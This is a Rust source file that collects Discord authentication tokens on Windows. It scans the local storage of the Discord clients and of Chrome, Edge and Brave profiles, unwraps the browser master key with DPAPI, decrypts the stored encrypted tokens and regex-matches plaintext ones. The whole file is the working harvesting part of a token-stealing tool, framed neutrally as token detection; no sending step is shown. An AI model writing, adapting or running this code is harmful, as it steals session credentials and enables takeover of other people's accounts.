use aes_gcm::{
    aead::{Aead, KeyInit},
    Aes256Gcm, Nonce,
};
use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use regex::Regex;
use serde_json::Value;
use std::collections::HashSet;
use std::fs;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

#[derive(Debug, Clone)]
pub struct DetectedToken {
    pub source: String,
    pub token: String,
}

pub fn find_system_tokens() -> Vec<DetectedToken> {
    let mut encrypted_results = Vec::new();
    let mut plain_results = Vec::new();
    let mut seen = HashSet::new();

    let token_re = Regex::new(
        r"(?:mfa\.[A-Za-z0-9_-]{84}|[A-Za-z0-9_-]{24,28}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{25,40})",
    )
    .expect("valid token regex");
    let enc_re =
        Regex::new(r#"dQw4w9WgXcQ:([A-Za-z0-9+/=]+)"#).expect("valid encrypted token regex");

    for (source, base_dir, is_discord_client) in candidate_locations() {
        let leveldb_dir = base_dir.join("Local Storage").join("leveldb");
        if !leveldb_dir.is_dir() {
            continue;
        }

        let master_key = if is_discord_client {
            read_dpapi_master_key(&base_dir.join("Local State"))
        } else {
            None
        };

        let Ok(entries) = fs::read_dir(&leveldb_dir) else {
            continue;
        };

        let mut files: Vec<(SystemTime, PathBuf)> = entries
            .flatten()
            .filter_map(|entry| {
                let path = entry.path();
                let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("");
                if ext != "ldb" && ext != "log" {
                    return None;
                }
                let mtime = entry
                    .metadata()
                    .and_then(|m| m.modified())
                    .unwrap_or(SystemTime::UNIX_EPOCH);
                Some((mtime, path))
            })
            .collect();

        // Newest files first so the active session token appears first
        files.sort_by(|a, b| b.0.cmp(&a.0));

        for (_mtime, path) in files {
            let Ok(bytes) = fs::read(&path) else {
                continue;
            };
            let text = String::from_utf8_lossy(&bytes);

            if let Some(ref key) = master_key {
                for cap in enc_re.captures_iter(&text) {
                    if let Some(b64_match) = cap.get(1) {
                        if let Some(decrypted) = decrypt_discord_token(b64_match.as_str(), key) {
                            if token_re.is_match(&decrypted) && seen.insert(decrypted.clone()) {
                                encrypted_results.push(DetectedToken {
                                    source: source.clone(),
                                    token: decrypted,
                                });
                            }
                        }
                    }
                }
            }

            if !is_discord_client || master_key.is_none() {
                for m in token_re.find_iter(&text) {
                    let tok = m.as_str().to_string();
                    if seen.insert(tok.clone()) {
                        plain_results.push(DetectedToken {
                            source: source.clone(),
                            token: tok,
                        });
                    }
                }
            }
        }
    }

    encrypted_results.extend(plain_results);
    encrypted_results
}

fn candidate_locations() -> Vec<(String, PathBuf, bool)> {
    let mut locs = Vec::new();

    if let Ok(appdata) = std::env::var("APPDATA") {
        let appdata = PathBuf::from(appdata);
        locs.push(("Discord".into(), appdata.join("discord"), true));
        locs.push(("Discord Canary".into(), appdata.join("discordcanary"), true));
        locs.push(("Discord PTB".into(), appdata.join("discordptb"), true));
    }

    if let Ok(localappdata) = std::env::var("LOCALAPPDATA") {
        let local = PathBuf::from(localappdata);
        let browsers = [
            ("Chrome", local.join("Google").join("Chrome").join("User Data")),
            ("Edge", local.join("Microsoft").join("Edge").join("User Data")),
            (
                "Brave",
                local
                    .join("BraveSoftware")
                    .join("Brave-Browser")
                    .join("User Data"),
            ),
        ];

        for (name, user_data) in browsers {
            if !user_data.is_dir() {
                continue;
            }
            locs.push((format!("{name} (Default)"), user_data.join("Default"), false));
            if let Ok(entries) = fs::read_dir(&user_data) {
                for entry in entries.flatten() {
                    let fname = entry.file_name();
                    let fname_str = fname.to_string_lossy();
                    if fname_str.starts_with("Profile ") && entry.path().is_dir() {
                        locs.push((format!("{name} ({fname_str})"), entry.path(), false));
                    }
                }
            }
        }
    }

    locs
}

fn read_dpapi_master_key(local_state_path: &Path) -> Option<[u8; 32]> {
    let raw = fs::read_to_string(local_state_path).ok()?;
    let json: Value = serde_json::from_str(&raw).ok()?;
    let enc_key_b64 = json
        .get("os_crypt")?
        .get("encrypted_key")?
        .as_str()?;

    let decoded = BASE64.decode(enc_key_b64).ok()?;
    if decoded.len() <= 5 || &decoded[..5] != b"DPAPI" {
        return None;
    }

    let unwrapped = dpapi_unprotect(&decoded[5..])?;
    if unwrapped.len() != 32 {
        return None;
    }
    let mut key = [0u8; 32];
    key.copy_from_slice(&unwrapped);
    Some(key)
}

fn decrypt_discord_token(b64_payload: &str, master_key: &[u8; 32]) -> Option<String> {
    let raw = BASE64.decode(b64_payload).ok()?;
    // Chromium v10 / v11 format: 3-byte prefix ("v10"/"v11"), 12-byte nonce, ciphertext + 16-byte tag
    if raw.len() < 3 + 12 + 16 {
        return None;
    }
    if &raw[..3] != b"v10" && &raw[..3] != b"v11" {
        return None;
    }

    let nonce = Nonce::from_slice(&raw[3..15]);
    let ciphertext = &raw[15..];

    let cipher = Aes256Gcm::new_from_slice(master_key).ok()?;
    let plaintext = cipher.decrypt(nonce, ciphertext).ok()?;
    let token = String::from_utf8(plaintext).ok()?;
    Some(token.trim().to_string())
}

#[cfg(windows)]
fn dpapi_unprotect(encrypted: &[u8]) -> Option<Vec<u8>> {
    use std::ptr;
    use windows_sys::Win32::Foundation::LocalFree;
    use windows_sys::Win32::Security::Cryptography::{CryptUnprotectData, CRYPT_INTEGER_BLOB};

    let mut in_blob = CRYPT_INTEGER_BLOB {
        cbData: encrypted.len() as u32,
        pbData: encrypted.as_ptr() as *mut u8,
    };
    let mut out_blob = CRYPT_INTEGER_BLOB {
        cbData: 0,
        pbData: ptr::null_mut(),
    };

    let ok = unsafe {
        CryptUnprotectData(
            &mut in_blob,
            ptr::null_mut(),
            ptr::null(),
            ptr::null_mut(),
            ptr::null(),
            0,
            &mut out_blob,
        )
    };

    if ok == 0 || out_blob.pbData.is_null() {
        return None;
    }

    let out = unsafe {
        let slice = std::slice::from_raw_parts(out_blob.pbData, out_blob.cbData as usize);
        let vec = slice.to_vec();
        LocalFree(out_blob.pbData as _);
        vec
    };

    Some(out)
}

#[cfg(not(windows))]
fn dpapi_unprotect(_encrypted: &[u8]) -> Option<Vec<u8>> {
    None
}
